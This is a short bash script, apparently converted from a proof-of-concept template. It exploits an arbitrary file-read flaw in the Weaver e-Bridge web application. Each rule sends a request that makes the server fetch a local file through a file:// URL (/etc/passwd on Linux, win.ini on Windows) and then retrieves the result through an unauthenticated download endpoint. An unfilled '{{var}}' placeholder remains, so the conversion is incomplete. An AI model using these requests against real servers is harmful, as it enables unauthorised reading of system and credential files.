#!/bin/bash
# Converted from pocs\weaver-ebridge-file-read.yml


echo "Using ./bin/httpie.exe to run rule linux0..."
./bin/httpie.exe GET "$1/wxjsapi/saveYZJFile?fileName=test&downloadUrl=file:///etc/passwd&fileExt=txt"

echo "Using ./bin/httpie.exe to run rule linux1..."
./bin/httpie.exe GET "$1/file/fileNoLogin/{{var}}"

echo "Using ./bin/httpie.exe to run rule windows0..."
./bin/httpie.exe GET "$1/wxjsapi/saveYZJFile?fileName=test&downloadUrl=file:///c://windows/win.ini&fileExt=txt"

echo "Using ./bin/httpie.exe to run rule windows1..."
./bin/httpie.exe GET "$1/file/fileNoLogin/{{var}}"
